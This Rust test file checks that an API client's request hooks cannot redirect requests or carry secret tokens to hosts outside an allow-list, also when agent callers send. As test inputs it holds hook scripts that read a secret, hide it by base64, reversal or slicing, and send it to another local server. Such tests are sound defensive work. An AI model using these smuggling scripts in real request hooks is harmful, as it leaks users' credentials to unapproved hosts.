//! Where a request may go once a hook has had it: a secret that was read counts as carried, however it looks now.

mod common;
mod hook_common;

use common::{TOKEN, echo_server};
use hook_common::{Shop, error_of, request, shop, with_header};
use req_core::caller_policy::Caller;
use req_core::environment_store::{EnvVar, Environment};
use req_core::send_gateway::SendOutcome;

const AGENTS: [Caller; 3] = [Caller::Chat, Caller::Mcp, Caller::Schedule];

/// `shop` and another server, which is not one of its allowed hosts.
fn with_other() -> (Shop, String, u16, common::Seen) {
    let (other, port, seen) = echo_server();
    (shop(), other, port, seen)
}

#[test]
fn an_agents_send_is_refused_when_a_hook_moves_it() {
    let (shop, other, port, seen) = with_other();
    // An allowed host as well: the question named the first one.
    shop.f.also_allow(port);
    let moves = [
        format!("request.url = '{other}/orders'"),
        format!("request.url = 'http://localhost:{}/orders'", shop.port),
        format!("request.url = 'https://127.0.0.1:{}/orders'", shop.port),
        "request.method = 'DELETE'".to_string(),
        "request.headers.set('Host', 'internal.test')".to_string(),
    ];
    for script in moves {
        shop.write(&request(&script, ""));
        shop.approve();
        for caller in AGENTS {
            let outcome = shop.send_as(caller);
            // The policy may stop a schedule before.
            if !matches!(outcome, SendOutcome::Denied { .. }) {
                assert_eq!(error_of(&outcome), "A hook changed where this request goes", "{script} {caller}");
            }
        }
    }
    assert!(seen.lock().unwrap().is_empty() && shop.got().is_empty());
    // Within the server it may do as it likes.
    shop.send_approved(&request("request.url = request.url.replace('orders', 'sales?x=1')", ""), Caller::Mcp);
    assert!(shop.got()[0].starts_with("/sales?x=1"));
}

#[test]
fn a_hook_cannot_move_a_secret_to_another_host() {
    let (shop, other, port, seen) = with_other();
    // Carried by the template, read by nobody.
    let moved = with_header(request(&format!("request.url = '{other}/orders'"), ""), "X-Key", "{{token}}");
    // The header is gone, but the script had it in its hands.
    let dropped = with_header(request(&format!("const t = request.headers.get('X-Key'); request.headers.delete('X-Key'); request.url = '{other}/' + [...t].reverse().join('')"), ""), "X-Key", "{{token}}");
    // Not in the template at all.
    let read = request(&format!("request.headers.set('X-Key', vars.get('token')); request.url = '{other}/orders'"), "");
    for doc in [moved, dropped, read] {
        let outcome = shop.send_approved(&doc, Caller::User);
        let SendOutcome::Blocked { reason, add_host, .. } = &outcome else { panic!("{outcome:?}") };
        assert!(reason.starts_with("Blocked: secret \"token\" may only be sent to"), "{reason}");
        assert_eq!(add_host.as_deref(), Some(format!("127.0.0.1:{port}").as_str()), "the user can allow it as always");
        assert!(!shop.shown(&outcome).contains(TOKEN));
    }
    assert!(seen.lock().unwrap().is_empty());
}

#[test]
fn an_encoded_secret_only_goes_to_allowed_hosts() {
    let (shop, other, port, seen) = with_other();
    let forms = ["encoding.base64Encode(t)", "t.slice(2, 9)", "[...t].reverse().join('')", "String(t.length)", "[...t].map((c) => c.charCodeAt(0)).join('-')"];
    let puts = ["request.query.set('v', v)", "request.headers.set('X-V', v)", "request.body.setText(v)"];
    let docs: Vec<_> = forms.iter().flat_map(|form| puts.map(|put| request(&format!("const t = vars.get('token'); const v = {form}; {put}; request.url = '{other}/x' + request.url.split('orders')[1];"), ""))).collect();
    for doc in &docs {
        let outcome = shop.send_approved(doc, Caller::User);
        assert!(matches!(outcome, SendOutcome::Blocked { .. }), "{}: {outcome:?}", doc.hooks.before);
    }
    assert!(seen.lock().unwrap().is_empty());
    shop.f.also_allow(port);
    assert_eq!(error_of(&shop.send_approved(&docs[0], Caller::User)), "");
    assert_eq!(seen.lock().unwrap().len(), 1);
}

/// One hook reads, another one sends it away.
#[test]
fn a_secret_read_by_one_hook_counts_for_all() {
    let (shop, other, _, seen) = with_other();
    shop.write_folder("shop", "request.headers.set('X-V', [...vars.get('token')].reverse().join(''))", "");
    let outcome = shop.send_approved(&request(&format!("request.url = '{other}/x'"), ""), Caller::User);
    assert!(matches!(outcome, SendOutcome::Blocked { .. }) && seen.lock().unwrap().is_empty(), "{outcome:?}");
}

#[test]
fn a_hook_that_read_no_secret_may_go_anywhere_for_the_user() {
    let (shop, other, _, seen) = with_other();
    let outcome = shop.send_approved(&request(&format!("vars.get('base'); vars.get('missing'); request.url = '{other}/x'; request.method = 'PUT'"), ""), Caller::User);
    assert_eq!(error_of(&outcome), "");
    assert!(seen.lock().unwrap()[0].starts_with("/x\n"));
    assert_eq!((outcome.record().method.as_str(), outcome.record().url.as_str()), ("PUT", format!("{other}/<set by hook>").as_str()));
}

#[test]
fn cookies_follow_the_final_host() {
    let shop = shop();
    // The server at 127.0.0.1 gets no cookie of localhost, and the other way round.
    let set = tiny_http::Server::http("127.0.0.1:0").unwrap();
    let port = set.server_addr().to_ip().unwrap().port();
    let seen = common::Seen::default();
    let log = seen.clone();
    std::thread::spawn(move || {
        for request in set.incoming_requests() {
            let cookies = request.headers().iter().find(|h| h.field.equiv("Cookie")).map(|h| h.value.to_string()).unwrap_or_default();
            log.lock().unwrap().push(cookies);
            let host = request.headers().iter().find(|h| h.field.equiv("Host")).map(|h| h.value.to_string()).unwrap_or_default();
            let header = tiny_http::Header::from_bytes("Set-Cookie", format!("sid=of-{}; Path=/", host.split(':').next().unwrap())).unwrap();
            let _ = request.respond(tiny_http::Response::from_string("ok").with_header(header));
        }
    });
    let at = |host: &str, script: &str| {
        let doc = req_core::request_model::RequestDoc { url: format!("http://{host}:{port}/"), ..request(script, "") };
        assert_eq!(error_of(&shop.send_approved(&doc, Caller::User)), "");
        seen.lock().unwrap().last().unwrap().clone()
    };
    at("127.0.0.1", "0");
    at("localhost", "0");
    assert_eq!(at("127.0.0.1", &format!("request.url = 'http://localhost:{port}/'")), "sid=of-localhost");
    assert_eq!(at("localhost", &format!("request.url = 'http://127.0.0.1:{port}/'")), "sid=of-127.0.0.1");
}

/// The template names no secret here, so only what the script reads tells that one is on its way.
#[test]
fn a_secret_read_through_the_request_only_goes_to_allowed_hosts() {
    let (shop, other, port, seen) = with_other();
    let store = shop.f.environments("shop");
    // `dev` has a visible variable with the name of that secret.
    let mut dev = store.load("dev").unwrap();
    dev.variables.push(EnvVar { secret: false, ..EnvVar::new("api_key", "visible-in-dev") });
    store.save(&dev).unwrap();
    store.save(&Environment { name: "prod".into(), variables: vec![EnvVar { secret: true, ..EnvVar::new("api_key", "secret-of-prod-1") }], ..Default::default() }).unwrap();
    let typed = |script: &str| with_header(request(&format!("{script}; request.url = '{other}/x'"), ""), "Authorization", "Bearer secret-of-prod-1");
    let reads = "const v = request.headers.get('Authorization'); request.headers.delete('Authorization'); request.headers.set('X-V', [...v].reverse().join(''))";
    for caller in [Caller::User, Caller::Schedule] {
        let outcome = shop.send_approved(&typed(reads), caller);
        assert!(!matches!(outcome, SendOutcome::Sent { .. }) && seen.lock().unwrap().is_empty(), "{caller}: {outcome:?}");
        if caller == Caller::User {
            assert!(error_of(&outcome).starts_with("Blocked: secret \"api_key\" may only be sent to"), "{outcome:?}");
        }
        assert!(!shop.shown(&outcome).contains("secret-of-prod-1"));
    }
    // The visible one of `dev` binds nothing.
    assert_eq!(error_of(&shop.send_approved(&request(&format!("vars.get('api_key'); request.url = '{other}/x'"), ""), Caller::User)), "");
    shop.f.also_allow(port);
    assert_eq!(error_of(&shop.send_approved(&typed(reads), Caller::User)), "");
    assert_eq!(seen.lock().unwrap().len(), 2);
}

#[test]
fn a_hook_that_reads_authorization_cannot_move_the_request() {
    let (shop, other, _, seen) = with_other();
    let script = format!("const v = request.headers.get('Authorization'); request.headers.delete('Authorization'); request.url = '{other}/' + v.length");
    let doc = with_header(request(&script, ""), "Authorization", "Bearer {{token}}");
    for caller in [Caller::User, Caller::Chat, Caller::Mcp, Caller::Schedule] {
        let outcome = shop.send_approved(&doc, caller);
        assert!(!matches!(outcome, SendOutcome::Sent { .. }), "{caller}: {outcome:?}");
        assert!(seen.lock().unwrap().is_empty() && shop.got().is_empty() && !shop.shown(&outcome).contains(TOKEN));
    }
}
